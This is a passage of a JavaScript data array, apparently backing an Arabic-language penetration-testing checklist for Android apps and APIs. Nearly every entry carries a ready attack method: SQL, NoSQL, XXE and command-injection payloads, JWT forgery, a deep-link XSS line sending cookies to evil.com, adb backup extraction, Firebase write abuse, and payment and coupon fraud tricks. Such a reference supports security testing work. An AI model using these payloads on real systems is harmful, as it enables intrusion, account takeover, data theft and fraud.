        {t:"Content Provider SQL Injection",s:"critical",sc:"drozer: content --query content://com.target/users --where \"1=1 OR 1=1\" يرجع كل الـ rows. جرب UNION-based لسحب tables تانية من الـ database."},
        {t:"Content Provider Path Traversal",s:"critical",sc:"content --read content://com.target.fileprovider/files/../../../data/data/com.target/shared_prefs/tokens.xml لقراءة أي ملف في الـ app sandbox."},
        {t:"Unauthorized Content Access",s:"high",sc:"استخدم drozer لتصفح الـ content provider بدون ما تكون installed app: content --query content://com.target/private_data"},
        {t:"Content URI Permission Abuse",s:"high",sc:"الـ app بتستخدم grantUriPermission مع FLAG_GRANT_READ_URI_PERMISSION. ابعت intent لـ exported activity بـ URI لملف حساس واستغل الـ granted permission."},
        {t:"Arbitrary File Read",s:"critical",sc:"استغل path traversal في content provider أو file provider. اقرأ: /data/data/com.target/databases/users.db أو /data/data/com.target/shared_prefs/session.xml"},
        {t:"Arbitrary File Write",s:"critical",sc:"استغل exported file provider مع path traversal في الـ filename. اكتب ملف في مكان حساس زي الـ app directory أو عدل config file."},
        {t:"Arbitrary File Overwrite",s:"critical",sc:"ابعت intent بـ file URI يشاور على ملف حساس مع data جديدة. لو الـ app بتكتب بدون validate المسار هتقدر تعمل overwrite لأي ملف."},
        {t:"Arbitrary File Deletion",s:"high",sc:"استغل exported component بياخد file path عشان تمسح ملفات حساسة زي الـ auth tokens أو الـ database."},
        {t:"Path Traversal",s:"high",sc:"في أي functionality بتاخد filename من الـ user: ../../../data/data/com.target/shared_prefs/creds.xml"},
        {t:"Directory Traversal",s:"high",sc:"في download أو file manager: filename=../../sensitive_dir/ وشوف لو تقدر تعمل enumerate لـ directories خارج الـ allowed scope."},
        {t:"Zip Slip",s:"critical",sc:"ارفع zip بـ entries أسماؤها ../../../data/data/com.target/files/evil.sh. لو الـ app بتعمل extract بدون validate المسار، الملف هيتكتب خارج الـ intended directory."},
        {t:"Symlink Attack",s:"high",sc:"عمل symlink في external storage يشاور على ملف حساس في internal storage. لو الـ app بتقرأ بدون resolve symlinks هتقدر تقرأ internal files."},
        {t:"Backup Extraction",s:"high",sc:"allowBackup=true: adb backup -f backup.ab com.target.app ثم java -jar abe.jar unpack backup.ab backup.tar. هتشوف databases وSharedPreferences كلها."},
        {t:"External Storage Data Theft",s:"high",sc:"الـ app بتحفظ sensitive data على SD card. أي app عندها READ_EXTERNAL_STORAGE تقدر تقراها: adb shell ls /sdcard/Android/data/com.target/"},
        {t:"External Storage Tampering",s:"high",sc:"الـ app بتقرأ config من external storage. عدل الـ file قبل ما الـ app تقراه عشان تعمل config injection أو data manipulation."},
      ]},
      {icon:"&#x1F30D;",name:"WebView",sec:"android",items:[
        {t:"WebView XSS",s:"high",sc:"لو الـ WebView بتفتح URLs من user input أو deep link: javascript:alert(document.cookie) أو data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;"},
        {t:"DOM XSS via WebView",s:"high",sc:"الـ app بتمرر data من intent extras لـ WebView بدون sanitization. ابعت intent بـ extra فيها XSS payload وشوف لو بيتنفذ في الـ WebView context."},
        {t:"Stored XSS via WebView",s:"high",sc:"الـ WebView بتعرض user-generated content محفوظ على الـ server. حقن XSS payload في profile أو comment وشوف لو بيتنفذ في الـ mobile WebView."},
        {t:"Reflected XSS via WebView",s:"high",sc:"ابعت deep link بـ URL parameter فيها XSS payload. لو الـ app بتفتح الـ URL في WebView والـ server بيعكس الـ parameter بدون escape هيتنفذ الـ XSS."},
        {t:"JavaScript Interface Injection",s:"critical",sc:"الـ app عندها addJavascriptInterface. من أي XSS في الـ WebView: window.AndroidInterface.readFile('/data/data/com.target/databases/users.db')"},
        {t:"Universal Access Abuse",s:"critical",sc:"setAllowUniversalAccessFromFileURLs=true. افتح file:///data/data/com.target/shared_prefs/tokens.xml في الـ WebView وهتقدر تقراه عبر fetch() من أي origin."},
        {t:"File URL Abuse",s:"high",sc:"setAllowFileAccess=true. لو عندك XSS في file:// context تقدر تقرأ ملفات تانية في نفس الـ origin باستخدام XMLHttpRequest."},
        {t:"Local File Inclusion via WebView",s:"high",sc:"الـ WebView بتقبل URL من deep link. جرب: file:///data/data/com.target/shared_prefs/auth.xml أو file:///proc/self/maps"},
        {t:"Cross-App Scripting",s:"high",sc:"استغل exported WebView activity بتقبل arbitrary URLs. ابعت intent بـ URL يفتح file:// وينفذ JavaScript في context بامتيازات الـ target app."},
        {t:"WebView SOP Bypass",s:"high",sc:"الـ WebView بتفتح https://trusted.com في نفس WebView بتاعة file:// URLs. JavaScript من الـ file context يعمل request لـ trusted.com ويسرق الـ cookies."},
        {t:"Arbitrary URL Loading",s:"high",sc:"ابعت deep link بـ URL لـ malicious site. لو الـ WebView مش بتتحقق من الـ URL scheme بتفتح phishing page في context الـ app الرسمي."},
        {t:"WebView Open Redirect",s:"medium",sc:"الـ WebView بتتبع redirects من trusted domain لأي domain. استغل open redirect في trusted.com عشان ترمي الـ user على phishing page."},
      ]},
      {icon:"&#x1F517;",name:"Deep Links &amp; App Links",sec:"android",items:[
        {t:"Deep Link Hijacking",s:"high",sc:"الـ app بتستخدم custom scheme زي myapp://. سجل نفس الـ scheme في app تانية. لما الـ user يضغط link في browser، app بتاعتك هتفتح بدل الـ original."},
        {t:"Deep Link Authentication Bypass",s:"critical",sc:"جرب: myapp://dashboard أو myapp://account/settings مباشرة قبل login. لو الـ app بتفتح الـ screen بدون تتحقق من الـ session، عندك auth bypass."},
        {t:"Deep Link Authorization Bypass",s:"high",sc:"جرب: myapp://profile?id=12345 بـ user_id مش بتاعك. لو الـ app بتفتح profile أي user بدون authorization check، عندك IDOR."},
        {t:"Deep Link Parameter Injection",s:"high",sc:"الـ app بتاخد parameter من deep link وبتمرره لـ WebView أو API. جرب: myapp://open?url=javascript:alert(1) أو ?url=https://evil.com"},
        {t:"Deep Link Open Redirect",s:"medium",sc:"myapp://redirect?to=https://evil.com. لو الـ app بتعمل redirect بدون whitelist ممكن توجه الـ user لـ phishing page."},
        {t:"Deep Link XSS",s:"high",sc:"myapp://webview?url=javascript:fetch('https://evil.com?c='+document.cookie). لو الـ WebView بتفتح الـ URL من الـ deep link parameter مباشرة."},
        {t:"Universal Link Hijacking",s:"high",sc:"تحقق من assetlinks.json. لو مش معمول صح، أي app تانية تقدر تسجل نفس الـ domain وتستقبل universal links بتاعتها."},
        {t:"Magic Link Interception",s:"critical",sc:"الـ magic link بيفتح app بـ deep link بدون verified scheme. app بتاعتك تسجل نفس الـ scheme وتاخد الـ magic link token وتعمل ATO."},
        {t:"App Link Verification Bypass",s:"high",sc:"تحقق من assetlinks.json على الـ domain. لو مش موجود أو غلط، الـ deep link مش verified وأي app تقدر تستقبله بدل الـ original."},
        {t:"OAuth Redirect Hijacking via Deep Link",s:"critical",sc:"الـ OAuth redirect_uri بتستخدم custom scheme. سجل نفس الـ scheme في app تانية وهتاخد الـ authorization code وتعمل account takeover."},
      ]},
      {icon:"&#x1F4BE;",name:"Insecure Data Storage",sec:"android",items:[
        {t:"Plaintext Password Storage",s:"critical",sc:"adb shell run-as com.target.app cat /data/data/com.target.app/shared_prefs/user_prefs.xml. لو لاقيت password بـ plaintext، report فوري."},
        {t:"Plaintext Token Storage",s:"critical",sc:"adb shell run-as com.target.app cat /data/data/com.target.app/shared_prefs/auth.xml. auth tokens بدون encryption: أي malware يقدر يسرقها."},
        {t:"Plaintext Session Storage",s:"critical",sc:"adb shell run-as com.target.app sqlite3 /data/data/com.target.app/databases/app.db .dump. شوف لو session IDs مخزنة بدون تشفير."},
        {t:"Plaintext Refresh Token Storage",s:"critical",sc:"الـ refresh token أخطر من الـ access token لأنه طويل الأمد. لو محفوظ بـ plaintext في SharedPreferences، أي malicious app بـ root تقدر تسرقه وتعمل ATO."},
        {t:"SharedPreferences unencrypted",s:"high",sc:"فحص كل الـ .xml files في shared_prefs/. غالباً بتلاقي API keys أو user settings حساسة أو device tokens مش متشفرة."},
        {t:"SQLite database plaintext",s:"high",sc:"sqlite3 app.db .dump. شوف الـ tables كلها. غالباً بتلاقي message history أو payment info أو PII مخزنة بدون encryption."},
        {t:"External Storage sensitive files",s:"high",sc:"ls -la /sdcard/Android/data/com.target.app/. لو في ملفات حساسة زي exported reports، أي app عندها READ_EXTERNAL_STORAGE تقدر تقراها."},
        {t:"Logs leaking sensitive data via ADB",s:"medium",sc:"adb logcat | grep -i 'token\\|password\\|secret\\|key'. كتير من الـ apps بتعمل Log.d() لـ sensitive data في debug mode وبتفضل كده في production."},
        {t:"Clipboard sensitive data retention",s:"medium",sc:"الـ app مش بتعمل clear للـ clipboard بعد copy الـ password. أي app تانية تقدر تقرأ الـ clipboard content وتسرق الـ copied credentials."},
        {t:"Cache files containing sensitive responses",s:"medium",sc:"فحص: /data/data/com.target.app/cache/. بعض الـ apps بتعمل cache لـ API responses فيها tokens أو PII بدون encryption."},
      ]},
      {icon:"&#x1F511;",name:"Hardcoded Secrets &amp; Crypto",sec:"android",items:[
        {t:"Hardcoded API Keys",s:"critical",sc:"jadx-gui ثم Ctrl+F وابحث عن: AIza, AKIA, sk_live, pk_live, secret, api_key. أو: grep -r 'AIza\\|AKIA\\|sk_live' /path/to/decompiled/"},
        {t:"Hardcoded Passwords / Credentials",s:"critical",sc:"ابحث في الـ decompiled code عن: password=, passwd=, pwd=, credential=. غالباً بتلاقيها في database connection strings أو admin panel auth."},
        {t:"Hardcoded Encryption Keys",s:"critical",sc:"ابحث عن: SecretKeySpec, IvParameterSpec, new byte[]{. استخدم: grep -r 'SecretKeySpec' /decompiled/ وفحص القيم."},
        {t:"Private Keys / Certificates in APK",s:"critical",sc:"apktool d app.apk ثم: find . -name '*.pem' -o -name '*.key' -o -name '*.p12'. وجود private key في الـ APK يسمح بـ impersonation كامل."},
        {t:"Base64 used as encryption",s:"high",sc:"لقيت string بتبان مشفرة؟ جرب decode بـ base64. كتير من الـ developers بيعتقدوا إن base64 هو encryption وبيخزنوا passwords بيه."},
        {t:"Weak Crypto MD5 / SHA1 / DES",s:"high",sc:"ابحث عن: MessageDigest.getInstance(\"MD5\") أو getInstance(\"SHA-1\"). MD5 وSHA1 بيتكسروا في ثواني بـ rainbow tables لو الـ hash بدون salt."},
        {t:"AES ECB Mode",s:"high",sc:"ابحث عن: Cipher.getInstance(\"AES/ECB\"). ECB mode بيشفر كل block بشكل independent، يعني نفس الـ plaintext = نفس الـ ciphertext وبتبان patterns."},
        {t:"Static IV in AES-CBC",s:"high",sc:"الـ IV ثابتة في الكود: new byte[16] أو hardcoded bytes. IV ثابتة مع نفس الـ key بتحول AES-CBC لـ ECB فعلياً وبتكشف patterns."},
        {t:"Predictable RNG Math.random",s:"high",sc:"ابحث عن Math.random() في contexts أمنية زي token generation. Math.random مش cryptographically secure وممكن يتوقع."},
        {t:"Password hashing without salt",s:"high",sc:"الـ app بتعمل hash للـ password بدون salt. MD5(password) أو SHA1(password) بيتكسروا بـ rainbow tables. لازم: hash(password + unique_salt)."},
      ]},
      {icon:"&#x1F510;",name:"Local Authentication &amp; Runtime",sec:"android",items:[
        {t:"Local Authentication Bypass",s:"critical",sc:"الـ app بتعمل check local PIN قبل الـ main screen. فحص الـ code وشوف لو الـ check ممكن يتخطى بـ adb am start مباشرة للـ MainActivity أو عبر Frida hook."},
        {t:"Biometric Authentication Bypass",s:"critical",sc:"Frida: hook البـ BiometricPrompt.AuthenticationCallback.onAuthenticationSucceeded. اعمل force call لـ method دي بدون fingerprint حقيقي وشوف لو الـ app بتعمل bypass."},
        {t:"Root Detection Bypass",s:"high",sc:"استخدم Magisk Hide أو Frida script يعمل hook على isRooted() ويرجع false. بعدها شغل الـ app على rooted device وافتح كل الـ debug features."},
        {t:"Dynamic Code Loading Abuse",s:"high",sc:"الـ app بتحمل DEX/JAR من external storage. لو ممكن تحل محل الـ file ده بـ malicious DEX هتنفذ code بامتيازات الـ app."},
        {t:"Reflection Abuse",s:"high",sc:"الـ app بتستخدم Reflection بتاخد class name من user input. جرب حقن: com.target.app.AdminClass أو method names حساسة."},
        {t:"Native Library Injection",s:"high",sc:"لو الـ app بتحمل .so files من external storage. استبدل الـ .so بـ malicious library بتعمل reverse shell أو تسرق الـ data."},
        {t:"Fragment Injection",s:"high",sc:"PreferenceActivity مع exported=true. ابعت intent بـ :android:show_fragment=com.target.app.AdminFragment وشوف لو تقدر تشغل hidden admin fragments."},
        {t:"Memory Dump sensitive data in RAM",s:"high",sc:"استخدم fridump أو objection dump memory. tokens وpasswords بتفضل في الـ RAM حتى بعد logout: strings -n 8 dump.bin | grep -i token"},
      ]},
      {icon:"&#x1F3AF;",name:"Advanced Android Attacks",sec:"android",items:[
        {t:"StrandHogg Android less than 10",s:"critical",sc:"عمل app بـ taskAffinity نفس package الـ target وlaunchMode=singleTask. لما الـ user يفتح الـ target app، app بتاعتك بتظهر فوقيها وبتسرق credentials."},
        {t:"StrandHogg 2.0 Android less than 11",s:"critical",sc:"CVE-2020-0423. malicious app تعمل startActivity بـ manipulated task state. بدون taskAffinity، app بتاعتك تظهر فوق أي target app."},
        {t:"Task Hijacking",s:"high",sc:"الـ target activity بـ launchMode=singleTask وtaskAffinity قابلة للـ hijack. عمل app تبدأ الـ task ده، الـ target app لما تفتح هتلاقي نفسها في task بتاعتك."},
        {t:"Task Reparenting Abuse",s:"high",sc:"الـ activity بـ allowTaskReparenting=true. لما تبدأ الـ activity من app بتاعتك ثم تفتح الـ target app، الـ activity بتنتقل لـ task الـ target."},
        {t:"Notification Hijacking",s:"medium",sc:"الـ app بتبعت broadcast بـ notification data. app تانية بتسمع الـ broadcasts دي تقدر تقرأ notification content فيها OTP أو messages."},
        {t:"Tapjacking over sensitive input",s:"high",sc:"عمل transparent overlay فوق الـ target app بـ TYPE_SYSTEM_OVERLAY. الـ user بيضغط على buttons بتاعتك وهو فاكر إنه بيتفاعل مع الـ target app."},
        {t:"Overlay Attack",s:"high",sc:"استخدم SYSTEM_ALERT_WINDOW permission عشان ترسم UI فوق الـ login screen. اعمل fake login form تشبه الـ original وسرق الـ credentials."},
        {t:"Accessibility Service Abuse",s:"high",sc:"malicious app بـ Accessibility Service تقدر تقرأ كل الـ text على الشاشة، تعمل click على behalf of user، وتسرق كلمات المرور من password managers."},
        {t:"Push Token Hijacking",s:"high",sc:"الـ app بتبعت FCM token للـ server بدون verification. لو ممكن تسرق الـ token هتاخد كل الـ push notifications بما فيها OTPs."},
      ]},
      {icon:"&#x2601;&#xFE0F;",name:"Firebase &amp; Cloud Static",sec:"android",items:[
        {t:"Firebase Database Read Access",s:"critical",sc:"curl https://PROJECT_ID.firebaseio.com/.json. لو رجع data بدون auth، الـ database rules غلطة وأي حد يقدر يقرأ كل الـ data."},
        {t:"Firebase Database Write Access",s:"critical",sc:"curl -X PUT https://PROJECT_ID.firebaseio.com/users/VICTIM_ID.json -d '{\"admin\":true}'. لو نجح تقدر تعدل data أي user أو ترفع privileges."},
        {t:"Firebase Storage Exposure",s:"critical",sc:"curl https://firebasestorage.googleapis.com/v0/b/PROJECT_ID.appspot.com/o. لو رجع files listing بدون auth، كل الـ files مكشوفة."},
        {t:"Firebase Auth rules misconfigured",s:"critical",sc:"الـ rules بتسمح لأي authenticated user يعدل data أي user تاني. لو authenticated بـ anonymous auth، تقدر تكتب على أي record."},
        {t:"Cloud Bucket Misconfiguration S3 GCS",s:"critical",sc:"aws s3 ls s3://target-bucket --no-sign-request أو gsutil ls gs://target-bucket. لو نجح الـ bucket public وكل الـ files مكشوفة."},
        {t:"Firebase API Key exposed",s:"high",sc:"الـ Firebase API Key في الـ APK مش سر بذاتها. استخدمها مع Firebase REST API عشان تعمل enumerate للـ project resources وتكشف misconfigured rules."},
      ]},
    ]
  },
  {
    id:"burp",
    label:"&#x1F310;&nbsp; API / Burp &mdash; مع Burp Suite",
    labelClass:"section-burp",
    categories:[
      {icon:"&#x1F510;",name:"Authentication &amp; ATO",sec:"burp",items:[
        {t:"Authentication Bypass",s:"critical",sc:"جرب تبعت request للـ protected endpoint بدون Authorization header. أو عدل الـ response من 401 لـ 200 وشوف لو الـ app بتقبل."},
        {t:"Account Takeover ATO",s:"critical",sc:"ابحث عن أي flow بيسمح بتغيير email أو password. جرب: تغيير email بدون password confirmation، أو password reset بدون old password."},
        {t:"MFA Bypass",s:"critical",sc:"بعد ما تكمل الـ password step، جرب تروح مباشرة لـ /dashboard بدون ما تكمل الـ MFA step. أو جرب response manipulation على الـ MFA check."},
        {t:"2FA Bypass",s:"critical",sc:"جرب rate limit على الـ OTP endpoint. أو جرب response manipulation: {\"success\":false} تحولها لـ {\"success\":true} وشوف لو الـ client بيقبل."},
        {t:"OTP Bypass",s:"critical",sc:"جرب: OTP = 000000، أو ابعت الـ request بدون OTP خالص، أو عدل الـ response body من {\"valid\":false} لـ {\"valid\":true}."},
        {t:"Session Hijacking",s:"critical",sc:"شوف لو الـ session token مش بيتغير بعد login. أو لو الـ token predictable. حاول تعمل enumerate للـ tokens في Burp Intruder."},
        {t:"Session Fixation",s:"high",sc:"قبل login خد الـ session token. بعد login شوف لو نفس الـ token اتعمله reuse. لو آه قدر تديه لـ victim قبل ما يعمل login وهتاخد session بتاعته."},
        {t:"Password Reset Takeover",s:"critical",sc:"جرب: Host header injection في reset email، أو تغيير email parameter في الـ request لـ email بتاعك، أو استخدام reset token قديم."},
        {t:"Magic Link Takeover",s:"critical",sc:"Magic link بييجي على email. شوف لو الـ token في الـ URL موجود في referrer header لما الـ user يضغط على link داخل صفحة."},
        {t:"Email Verification Bypass",s:"high",sc:"سجل بـ email مش بتاعك وشوف لو تقدر تستخدم الـ account قبل verify الـ email. أو جرب تغيير الـ email بعد التسجيل بدون re-verification."},
        {t:"Phone Verification Bypass",s:"high",sc:"ابعت OTP request لنمبر وجرب الـ OTP على نمبر تاني. أو شوف لو الـ OTP قابل لـ brute force بدون rate limit."},
        {t:"Device Binding Bypass",s:"high",sc:"الـ app بتعمل bind session لـ device fingerprint. شوف لو ممكن تعمل spoof للـ fingerprint في الـ API request أو تنقل الـ session token لـ device تاني."},
        {t:"Account Recovery Abuse",s:"high",sc:"جرب تعمل account recovery بـ security questions. شوف لو في rate limit وشوف لو ممكن تعمل enumerate لـ security questions لـ accounts تانية."},
        {t:"Account Linking Abuse",s:"high",sc:"الـ app بتسمح تربط social accounts. جرب تربط account بتاعك بـ OAuth token مسروق وشوف لو بتحصل على access لـ account بتاعه."},
        {t:"Registration Logic Abuse",s:"medium",sc:"جرب تسجيل بـ email موجود بالفعل وشوف الـ error. أو تسجيل بـ email فيه spaces أو uppercase وشوف لو بيعمل duplicate account."},
      ]},
      {icon:"&#x1F513;",name:"Access Control &amp; IDOR",sec:"burp",items:[
        {t:"IDOR BOLA",s:"critical",sc:"في أي endpoint بياخد object ID، غير الـ ID لـ ID تاني: /api/orders/1337 تحولها لـ /api/orders/1338. وشوف لو بترجع data مش بتاعتك."},
        {t:"BFLA Broken Function Level Authorization",s:"critical",sc:"جرب calls لـ admin functions كـ user عادي: DELETE /api/users/other_user_id أو POST /api/admin/reset-all-sessions."},
        {t:"Horizontal Privilege Escalation",s:"critical",sc:"User A يوصل لـ data User B بنفس الـ role. غير account_id في request: GET /api/profile?user_id=VICTIM_ID وانت مسجل بـ account تاني."},
        {t:"Vertical Privilege Escalation",s:"critical",sc:"User عادي يعمل admin actions. جرب: إضافة role=admin أو is_admin=true في الـ request body أو ابعت requests لـ /api/admin/* endpoints."},
        {t:"Role Manipulation",s:"critical",sc:"بعد login شوف الـ JWT payload. جرب تغيير role من \"user\" لـ \"admin\" وابعت الـ modified token وشوف لو الـ server بيقبل."},
        {t:"Permission Bypass",s:"high",sc:"الـ app بتخفي بعض الـ UI elements حسب الـ permissions، بس الـ API نفسها مفيش عليها authorization check. ابعت الـ API request مباشرة من Burp."},
        {t:"Cross-Account Access",s:"critical",sc:"في multi-account features، جرب تعمل action على account تاني: POST /api/transfer بـ from_account=VICTIM_ACCOUNT."},
        {t:"Tenant Escape",s:"critical",sc:"في multi-tenant apps، غير الـ tenant_id في الـ request وشوف لو بتوصل لـ data tenant تاني. Critical في SaaS apps."},
        {t:"Mass Assignment",s:"high",sc:"ابعت extra fields في الـ JSON body: {\"username\":\"test\", \"is_admin\":true, \"role\":\"admin\"} وشوف لو الـ server بيعملهم assign."},
        {t:"API Version Bypass",s:"high",sc:"جرب /api/v1/ بدل /api/v2/. غالباً الـ v1 بيكون بدون الـ security patches الجديدة. أو جرب /api/v0/ أو /api/beta/"},
      ]},
      {icon:"&#x1F489;",name:"Injection",sec:"burp",items:[
        {t:"SQL Injection",s:"critical",sc:"في أي parameter: ' OR '1'='1 أو ' OR 1=1-- وشوف الـ error messages. استخدم sqlmap -u 'https://api.target.com/users?id=1' --dbs"},
        {t:"Blind SQL Injection",s:"critical",sc:"مفيش error message. جرب time-based: ' AND SLEEP(5)-- أو boolean-based: ' AND 1=1-- vs ' AND 1=2-- وشوف الـ response differences."},
        {t:"Time-Based SQL Injection",s:"critical",sc:"ابعت: '; WAITFOR DELAY '0:0:5'-- (MSSQL) أو ' AND SLEEP(5)-- (MySQL) وقيس الـ response time. 5 ثواني تأخير = SQLi."},
        {t:"NoSQL Injection",s:"high",sc:"في MongoDB: {\"username\":{\"$gt\":\"\"}, \"password\":{\"$gt\":\"\"}} أو {\"username\":\"admin\",\"password\":{\"$ne\":\"wrong\"}} في login endpoints."},
        {t:"LDAP Injection",s:"high",sc:"في login أو search: *)(uid=*))(|(uid=* أو admin)(&)(|). عشان تعمل bypass للـ LDAP query وتعمل authentication bypass."},
        {t:"XXE XML External Entity",s:"critical",sc:"في أي endpoint بياخد XML: &lt;?xml version=\"1.0\"?&gt;&lt;!DOCTYPE foo [&lt;!ENTITY xxe SYSTEM \"file:///etc/passwd\"&gt;]&gt;&lt;root&gt;&amp;xxe;&lt;/root&gt;"},
        {t:"SSTI Server-Side Template Injection",s:"critical",sc:"في أي input بيتعرض في response: {{7*7}} أو ${7*7} أو #{7*7}. لو الـ response رجع 49 عندك SSTI. استخدم tplmap لـ exploitation."},
        {t:"Command Injection",s:"critical",sc:"في أي parameter بيبدو إنه system command: ; ls أو | id أو && whoami. مثال: filename=test.pdf; cat /etc/passwd"},
        {t:"Code Injection",s:"critical",sc:"في eval() أو exec() contexts: ;system('id'); أو \";import os;os.system('id')\". ابحث عن parameters بتتعمل execute كـ code على الـ server."},
        {t:"XML Injection",s:"medium",sc:"في forms بتبعت XML: أضف special chars زي &lt; &gt; &amp; وشوف لو في parsing errors. جرب تحقن elements جديدة في الـ XML structure."},
        {t:"CRLF Injection",s:"medium",sc:"في parameters بتيجي في HTTP headers: أضف %0d%0a وشوف لو تقدر تحقن headers جديدة: /redirect?url=https://evil.com%0d%0aSet-Cookie:session=evil"},
        {t:"Header Injection",s:"medium",sc:"في custom headers زي X-Forwarded-For: جرب تحقن IP بتاعك عشان تعمل bypass IP-based rate limiting أو access control."},
      ]},
      {icon:"&#x1F511;",name:"OAuth / SSO / JWT",sec:"burp",items:[
        {t:"OAuth Account Takeover",s:"critical",sc:"في OAuth flow، شوف لو الـ state parameter مش موجود أو ثابت. ده CSRF. أو شوف لو redirect_uri قابلة للـ manipulation لسرقة الـ code."},
        {t:"OAuth CSRF Login CSRF",s:"high",sc:"الـ OAuth request بدون state parameter. عمل CSRF attack يبدأ OAuth flow بـ account بتاعك. لما الـ victim يكمل الـ flow، account بتاعه هيتربط بـ account بتاعك."},
        {t:"OAuth Token Theft",s:"critical",sc:"شوف لو الـ access token موجود في URL fragment أو في Referrer header. أو لو في open redirect في الـ OAuth flow يمكن استخدامه لسرقة الـ token."},
        {t:"OAuth Scope Escalation",s:"high",sc:"الـ app طلبت scope معين (read:profile). جرب تضيف scopes تانية في الـ request: read:profile write:profile admin وشوف لو الـ server بيديهالك."},
        {t:"Authorization Code Theft",s:"critical",sc:"في OAuth flow، لو في open redirect في الـ redirect_uri domain. استخدمه عشان ترمي الـ code لـ server بتاعك قبل ما يتستخدم."},
        {t:"PKCE Bypass",s:"critical",sc:"الـ app بتستخدم PKCE بس الـ server مش بيتحقق. ابعت token request بدون code_verifier أو بـ code_verifier غلط وشوف لو بيديك token."},
        {t:"OAuth Mix-Up Attack",s:"high",sc:"في multi-provider OAuth، جرب تبعت authorization code من provider A في request بتاع provider B. لو الـ server مش بيتحقق من الـ issuer ممكن يقبله."},
        {t:"SAML Account Takeover",s:"critical",sc:"عدل الـ SAML assertion في Burp: غير email أو role وابعته unsigned. لو الـ server مش بيتحقق من الـ signature هتاخد access."},
        {t:"JWT Forgery",s:"critical",sc:"decode الـ JWT من base64. عدل الـ payload (role=admin). جرب resign بـ weak secret أو استخدم algorithm=none."},
        {t:"JWT None Algorithm",s:"critical",sc:"عدل الـ JWT header: {\"alg\":\"none\"} وامسح الـ signature. ابعت JWT.payload. (بدون signature) وشوف لو الـ server بيقبل."},
        {t:"JWT Algorithm Confusion RS256 to HS256",s:"critical",sc:"غير الـ algorithm من RS256 لـ HS256 واعمل sign بـ public key الـ server كـ HMAC secret. الـ server ممكن يستخدم نفس الـ key للـ verify."},
        {t:"JWT Key Confusion",s:"critical",sc:"جرب توقع الـ JWT secret بـ wordlist: hashcat -a 0 -m 16500 jwt.txt wordlist.txt. أو استخدم jwt_tool للـ automated attacks."},
        {t:"JWT Replay",s:"high",sc:"الـ JWT بتاع user محذوف أو expired لسه شغال. شوف لو الـ server بيتحقق من revocation list أو بيتحقق بس من الـ signature والـ expiry."},
        {t:"JWT Privilege Escalation",s:"critical",sc:"عدل الـ JWT payload: {\"role\":\"user\"} لـ {\"role\":\"admin\"} أو {\"sub\":\"user123\"} لـ {\"sub\":\"admin\"} وشوف لو الـ server بيقبل."},
      ]},
      {icon:"&#x2699;&#xFE0F;",name:"Business Logic",sec:"burp",items:[
        {t:"Coupon Abuse",s:"high",sc:"جرب تطبق نفس الـ coupon أكتر من مرة في نفس الـ order. أو race condition: ابعت 10 requests في نفس اللحظة بنفس الـ coupon code بـ Turbo Intruder."},
        {t:"Referral Abuse Self-Referral",s:"high",sc:"عمل account تاني بـ email مختلف واستخدم referral code بتاعك. أو ابعت referral لنفسك بـ email alias مثل user+1@gmail.com."},
        {t:"Reward Cashback Abuse",s:"high",sc:"شوف لو ممكن تعمل action يدي reward ثم تعمل refund بس تحتفظ بالـ reward. أو جرب تعمل الـ action بـ minimum possible value."},
        {t:"Wallet Credit Abuse",s:"high",sc:"جرب negative amounts: {\"amount\": -100}. لو بياخدها ممكن تزود رصيدك. أو race condition في الـ transfer بين accounts."},
        {t:"Payment Manipulation",s:"critical",sc:"في checkout flow: عدل الـ price من 999 لـ 1. أو عدل currency من USD لـ currency بقيمة أقل. أو ابعت {\"amount\":0.01} لمنتج بـ $999."},
        {t:"Negative Amount Injection",s:"critical",sc:"ابعت negative quantity: {\"quantity\": -1, \"price\": 100}. لو الـ server بيضرب بدون validate، Order بـ -$100 هيزود رصيدك."},
        {t:"Currency Manipulation",s:"critical",sc:"غير الـ currency code في الـ request: {\"amount\":100, \"currency\":\"IRR\"} بدل \"USD\". 100 ريال إيراني = $0.0024."},
        {t:"Subscription Bypass",s:"high",sc:"بعد subscribe بـ trial، شوف الـ API response. لو في flag زي {\"is_premium\":true}، جرب replay للـ response ده على endpoints تانية."},
        {t:"Purchase Validation Bypass",s:"critical",sc:"الـ app بتتحقق من الـ in-app purchase على الـ server. شوف لو ممكن تبعت receipt مزور أو replay لـ valid receipt قديم لـ product تاني."},
        {t:"In-App Purchase Bypass",s:"critical",sc:"استخدم Lucky Patcher أو Frida لـ hook على الـ billing library. أو ابعت fake purchase confirmation للـ server مباشرة."},
        {t:"Race Condition",s:"critical",sc:"في أي operation بتتعمل مرة واحدة: ابعت 20-50 request في نفس اللحظة بـ Turbo Intruder وشوف لو بتنجح أكتر من مرة."},
        {t:"Double Spend",s:"critical",sc:"Race condition في الـ payment. ابعت withdraw request لـ full balance مرتين في نفس اللحظة. لو الـ check مش atomic ممكن يتم الاتنين."},
        {t:"Double Redemption",s:"high",sc:"شوف لو ممكن تعمل redeem لـ gift card أو voucher مرتين بـ race condition أو لو الـ status update مش atomic."},
        {t:"Rate Limit Bypass on sensitive endpoints",s:"high",sc:"جرب: X-Forwarded-For: different_IP لكل request أو غير الـ User-Agent. على login/OTP endpoints ده بيسمح بـ brute force."},
        {t:"Quota Bypass",s:"medium",sc:"الـ app بتحد عدد الـ requests أو الـ exports. جرب requests من accounts مختلفة على نفس الـ resource أو جرب header manipulation."},
        {t:"Multi-Account Abuse",s:"medium",sc:"شوف لو ممكن تستغل features مصممة لـ account واحد بـ multiple accounts. زي تحويل credit لـ main account ثم حذف الـ sub-accounts."},
      ]},
      {icon:"&#x1F310;",name:"GraphQL &amp; API Abuse",sec:"burp",items:[
        {t:"GraphQL Authorization Bypass",s:"critical",sc:"جرب query objects مش بتاعتك: {user(id:\"VICTIM_ID\"){email, phone, address}}. لو رجع data بدون error، الـ authorization مش موجودة."},
        {t:"GraphQL Injection",s:"high",sc:"في GraphQL arguments: جرب SQL injection، SSTI، أو NoSQL injection. الـ GraphQL layer ممكن يمرر الـ input لـ database query بدون sanitization."},
        {t:"GraphQL DoS depth limits missing",s:"medium",sc:"ابعت deeply nested query: {user{friends{friends{friends{friends{name}}}}}}. لو مفيش depth limit الـ server ممكن يـ timeout أو يـ OOM."},
        {t:"GraphQL Introspection sensitive mutations",s:"medium",sc:"query{__schema{types{name,fields{name}}}}. شوف كل الـ mutations والـ queries. ممكن تلاقي admin mutations مش موثقة."},
        {t:"Excessive Data Exposure",s:"high",sc:"شوف الـ API response كامل مش بس اللي بيعرضه الـ app. غالباً بيرجع fields زيادة زي internal_id, password_hash, admin_notes, phone_number."},
